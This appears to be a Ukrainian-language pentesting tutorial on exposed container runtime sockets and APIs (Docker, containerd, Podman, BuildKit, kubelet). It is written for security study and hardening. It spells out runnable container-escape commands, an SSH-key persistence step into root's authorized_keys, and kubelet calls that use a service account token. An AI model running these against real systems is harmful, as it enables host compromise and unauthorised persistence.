# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Відкриття API середовища виконання та демона

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Огляд

Багато реальних компрометацій контейнерів узагалі не починаються з виходу за межі простору імен. Вони починаються з доступу до площини керування середовищем виконання. Якщо робоче навантаження може взаємодіяти з `dockerd`, `containerd`, CRI-O, Podman або kubelet через змонтований сокет Unix чи відкритий TCP-слухач, зловмисник може отримати змогу запросити новий контейнер із ширшими привілеями, змонтувати файлову систему хоста, приєднатися до просторів імен хоста або отримати конфіденційні відомості про вузол. У таких випадках справжньою межею безпеки є API середовища виконання, а його компрометація фактично майже рівнозначна компрометації хоста.

Саме тому доступність сокета середовища виконання слід документувати окремо від засобів захисту ядра. Навіть контейнер зі стандартними налаштуваннями seccomp, можливостями та ізоляцією MAC може бути лише за одним викликом API від компрометації хоста, якщо всередині нього змонтовано `/var/run/docker.sock` або `/run/containerd/containerd.sock`. Ізоляція поточного контейнера на рівні ядра може працювати саме так, як задумано, тоді як площина керування середовищем виконання залишатиметься повністю відкритою.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Моделі доступу до демонів

Docker Engine традиційно надає доступ до привілейованого API через локальний сокет Unix за адресою `unix:///var/run/docker.sock`. Історично він також був доступний віддалено через TCP-слухачі, наприклад `tcp://0.0.0.0:2375`, або захищений TLS-слухач на порту `2376`. Відкриття віддаленого доступу до демона без надійного TLS і автентифікації клієнта фактично перетворює Docker API на віддалений інтерфейс із правами root.

containerd, CRI-O, Podman і kubelet мають подібні поверхні з високим рівнем впливу. Назви та робочі процеси відрізняються, але логіка незмінна. Якщо інтерфейс дає змогу виклику створювати робочі навантаження, монтувати шляхи хоста, отримувати облікові дані або змінювати запущені контейнери, це привілейований канал керування, і до нього слід відповідно ставитися.

Вебінтерфейс керування контейнерами може відкривати ту саму межу, не надаючи локальному обліковому запису прямого доступу до сокета. Наприклад, у [проблемі Portainer #493](https://github.com/portainer/portainer/issues/493) задокументовано скидання пароля адміністратора без автентифікації у застарілій збірці 1.11.1. Розглядайте локально доступний інтерфейс лише як привід для перевірки: з’ясуйте, яку збірку встановлено, як працює автентифікація, чи маєте ви фактичний контроль адміністратора та чи може керована ним кінцева точка створювати контейнери зі змонтованим для запису каталогом хоста. У [документації Portainer](https://docs.portainer.io/admin/environments/add/docker/socket) зазначено, що керування через сокет потребує доступу до сокета Docker; безкореневий або обмежений режим кінцевої точки зменшує вплив на хост. Не робіть висновків про вразливість автентифікації чи доступ із правами root на хості лише за назвою процесу, портом або рядком версії.

Варто перевірити такі поширені локальні шляхи:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

У старіших або спеціалізованіших стека́х також можуть бути доступні такі кінцеві точки, як `dockershim.sock`, `frakti.sock` або `rktlet.sock`. У сучасних середовищах вони трапляються рідше, але виявивши їх, слід виявляти таку саму обережність, адже це поверхні керування середовищем виконання, а не звичайні сокети застосунків.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Перевірте еквівалентні форми монтування Docker API на проксі керування

Інтерфейс керування може дозволяти створювати контейнери, водночас забороняючи монтування каталогів хоста. І рядки `HostConfig.Binds`, і об’єкти `HostConfig.Mounts` можуть запитувати монтування каталогів через API Docker. Проксі Portainer для створення контейнерів перевіряв `Binds`, але пропускав записи `Mounts` із `Type: "bind"`. Автентифікований користувач без прав адміністратора, який має право створювати контейнери, міг скористатися альтернативним полем попри обмеження на монтування каталогів.<sup>[[3]](#references)[[4]](#references)</sup>Відповідний фрагмент тіла запиту:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Якщо вразливий проксі приймає запит, демон монтує джерело зі своїми привілеями; монтування з правом запису може відкрити контейнеру файли хоста. Це прогалина в авторизації проксі, а не неавтентифікований доступ до демона Docker. Перевірте обидва формати API, оцінюючи обмеження проксі на монтування каталогів.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Безпечний віддалений доступ

Якщо демон потрібно зробити доступним поза локальним сокетом, з’єднання слід захистити за допомогою TLS, а бажано — взаємної автентифікації, щоб демон перевіряв клієнта, а клієнт — демон. Звичка відкривати демон Docker через незахищений HTTP заради зручності — одна з найнебезпечніших помилок адміністрування контейнерів, адже можливостей API достатньо, щоб безпосередньо створювати привілейовані контейнери.

Історично конфігурація Docker мала такий вигляд:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

На хостах із systemd для обміну даними з демоном також може використовуватися `fd://`, що означає: процес успадковує попередньо відкритий сокет від systemd, а не прив’язує його безпосередньо сам. Головний висновок полягає не в точному синтаксисі, а в наслідках для безпеки. Щойно демон починає прослуховувати з’єднання поза локальним сокетом із суворо обмеженими правами доступу, захист транспортного рівня та автентифікація клієнта стають обов’язковими, а не просто додатковими заходами захисту.

## <span class="translation-source-anchor" id="abuse"></span>Зловживання

Якщо сокет середовища виконання присутній, з’ясуйте, який саме це сокет, чи є сумісний клієнт і чи можливий доступ через звичайний HTTP або gRPC:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Ці команди корисні, оскільки дають змогу розрізнити неактивний шлях, змонтований, але недоступний сокет і активний привілейований API. Якщо клієнт працює, наступне запитання — чи може API запустити новий контейнер із монтуванням каталогу хоста або спільним використанням простору імен хоста.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Якщо клієнт не встановлено

Відсутність `docker`, `podman` чи іншого зручного інтерфейсу командного рядка не означає, що сокет безпечний. Docker Engine використовує HTTP через свій Unix-сокет, а Podman надає як сумісний із Docker API, так і власний API Libpod через `podman system service`. Отже, для керування демоном може вистачити мінімального середовища, у якому є лише `curl`:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Якщо виконання коду PHP обмежене директивою `open_basedir`, [з’єднання через Unix-сокети залишаються окремим способом доступу](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir), якщо процес PHP має дозвіл ОС на підключення.

Це важливо під час постексплуатаційного аналізу, оскільки захисники іноді видаляють стандартні клієнтські виконувані файли, але залишають змонтованим сокет керування. На хостах Podman пам’ятайте, що шлях із високими привілеями відрізняється для rootful- і rootless-розгортань: `unix:///run/podman/podman.sock` для rootful-екземплярів служби та `unix://$XDG_RUNTIME_DIR/podman/podman.sock` для rootless-екземплярів.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Повний приклад: від сокета Docker до root-доступу на хості

Якщо доступний `docker.sock`, класичний спосіб виходу — запустити новий контейнер, змонтувати кореневу файлову систему хоста, а потім виконати в ній `chroot`:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Це дає змогу безпосередньо виконувати команди від імені root хоста через демон Docker. Вплив не обмежується читанням файлів. Опинившись у новому контейнері, зловмисник може змінювати файли хоста, викрадати облікові дані, закріплюватися в системі або запускати додаткові привілейовані робочі навантаження.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Повний приклад: від сокета Docker до просторів імен хоста

Якщо зловмисник віддає перевагу входу в простори імен замість доступу лише до файлової системи:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Цей шлях забезпечує доступ до хоста, змушуючи середовище виконання створити новий контейнер із явним доступом до просторів імен хоста, а не використовуючи вразливість наявного контейнера.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Схема закріплення через сокет Docker

Керування середовищем виконання можна також використовувати для закріплення в системі, а не лише для одноразового запуску оболонки. Типова схема: створити допоміжний контейнер із монтуванням хоста, записати дозволені дані для доступу або хук запуску у змонтовану файлову систему хоста, а потім перевірити, чи використовує їх хост.

Приклад:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Залежно від того, що саме оператор хоче продемонструвати, так само можна використати модулі systemd, фрагменти cron, файли запуску програм або ключі SSH. Важливо, що постійна зміна вноситься через повноваження демона середовища виконання на рівні файлової системи хоста, а не завдяки додатковим привілеям у вихідному контейнері.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Перехід через помічник, що працює з API Docker напряму

Якщо CLI Docker відсутній, той самий сценарій із допоміжним контейнером і монтуванням хоста можна реалізувати через HTTP поверх Unix-сокета. Типовий порядок дій: перевірити API, створити допоміжний контейнер із прив’язкою каталогу хоста, запустити його, створити екземпляр exec і запустити цей exec.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Запит `/exec/<id>/start` залежить від повернутого ідентифікатора exec, але суть безпеки не залежить від конкретного формату JSON: доступ до API демона Docker, запущеного від root, достатній, щоб запросити потужніше допоміжне робоче навантаження.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Повний приклад: сокет containerd

Змонтований сокет `containerd` зазвичай не менш небезпечний:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Якщо доступний клієнт, подібніший до Docker, `nerdctl` може бути зручнішим за `ctr`, оскільки він підтримує знайомі прапорці, як-от `--privileged`, `--pid=host` і `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Наслідком знову є компрометація хоста. Навіть якщо інструменти, специфічні для Docker, відсутні, інший API середовища виконання може надавати ті самі адміністративні повноваження. На вузлах Kubernetes для розвідки та взаємодії з контейнерами може вистачити й `crictl`, оскільки він безпосередньо звертається до кінцевої точки CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Сокет BuildKit

`buildkitd` легко не помітити, адже його часто вважають «лише серверною частиною збирання», але демон усе одно є привілейованою площиною керування. Доступний сокет `buildkitd.sock` може дати зловмиснику змогу виконувати довільні кроки збирання, перевіряти можливості робочого вузла, використовувати локальні контексти зі скомпрометованого середовища, а також запитувати небезпечні дозволи, як-от `network.host` або `security.insecure`, якщо демон налаштовано на їх надання.

На початку корисно виконати такі дії:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Якщо демон приймає запити на збирання, перевірте, чи доступні небезпечні дозволи:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Точний вплив залежить від конфігурації демона, але служба BuildKit із правами root і поблажливими дозволами — не нешкідлива зручність для розробників. Ставтеся до неї як до ще однієї цінної адміністративної поверхні атаки, особливо на виконавцях CI та спільних вузлах збирання.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>Kubelet API через TCP

Kubelet не є середовищем виконання контейнерів, але він усе ще є частиною площини керування вузлом і часто фігурує в обговоренні меж довіри. Якщо захищений порт kubelet `10250` доступний із робочого навантаження або розкрито облікові дані вузла, kubeconfig чи права проксі, зловмисник може перелічити поди, отримати журнали, або виконувати команди в контейнерах на вузлі, жодного разу не взаємодіючи з етапом admission API-сервера Kubernetes.

Почніть із простого виявлення:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Якщо шлях через kubelet або проксі API-сервера дозволяє `exec`, клієнт із підтримкою WebSocket може використати це для виконання коду в інших контейнерах на вузлі. Саме тому `nodes/proxy` із дозволом лише на `get` небезпечніший, ніж здається: запит усе одно може досягти кінцевих точок kubelet, які виконують команди, а такі прямі взаємодії з kubelet не відображаються у звичайних журналах аудиту Kubernetes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Перевірки

Мета цих перевірок — з’ясувати, чи може контейнер досягти будь-якої площини керування, яка мала залишатися за межами межі довіри.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Що тут важливо:

- Змонтований сокет середовища виконання зазвичай є прямим адміністративним засобом, а не просто джерелом витоку інформації.
- TCP-слухач на `2375` без TLS слід вважати умовою віддаленої компрометації.
- Змінні середовища, як-от `DOCKER_HOST`, часто свідчать, що робоче навантаження навмисно налаштоване на взаємодію із середовищем виконання на хості.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Типові налаштування середовищ виконання

| Середовище виконання / платформа | Стан за замовчуванням | Поведінка за замовчуванням | Поширене послаблення вручну |
| --- | --- | --- | --- |
| Docker Engine | За замовчуванням — локальний Unix-сокет | `dockerd` прослуховує локальний сокет, а демон зазвичай працює з правами root | монтування `/var/run/docker.sock`, відкриття `tcp://...:2375`, слабкий TLS або його відсутність на `2376` |
| Podman | За замовчуванням — CLI без демона | Для звичайного локального використання не потрібен довготривалий привілейований демон; сокети API все ще можуть бути відкриті, якщо ввімкнено `podman system service` | відкриття `podman.sock`, широке використання сервісу, використання API з правами root |
| containerd | Локальний привілейований сокет | Адміністративний API, доступний через локальний сокет і зазвичай використовуваний інструментами вищого рівня | монтування `containerd.sock`, широкий доступ до `ctr` або `nerdctl`, відкриття привілейованих просторів імен |
| CRI-O | Локальний привілейований сокет | Кінцева точка CRI призначена для довірених компонентів на вузлі | монтування `crio.sock`, відкриття кінцевої точки CRI для недовірених робочих навантажень |
| Kubernetes kubelet | API керування на рівні вузла | Kubelet не має бути широко доступним із Pod; доступ може відкривати стан pod, облікові дані та функції виконання — залежно від автентифікації й авторизації | монтування сокетів або сертифікатів kubelet, слабка автентифікація kubelet, мережа хоста разом із доступною кінцевою точкою kubelet |



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Експлуатація сокета containerd, частина 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Ризики обходу Kubernetes API Server](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Повідомлення з безпеки Portainer — обхід обмеження bind-mount через HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist — безпека віртуалізації: випадки програм-вимагачів для ESXi та Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
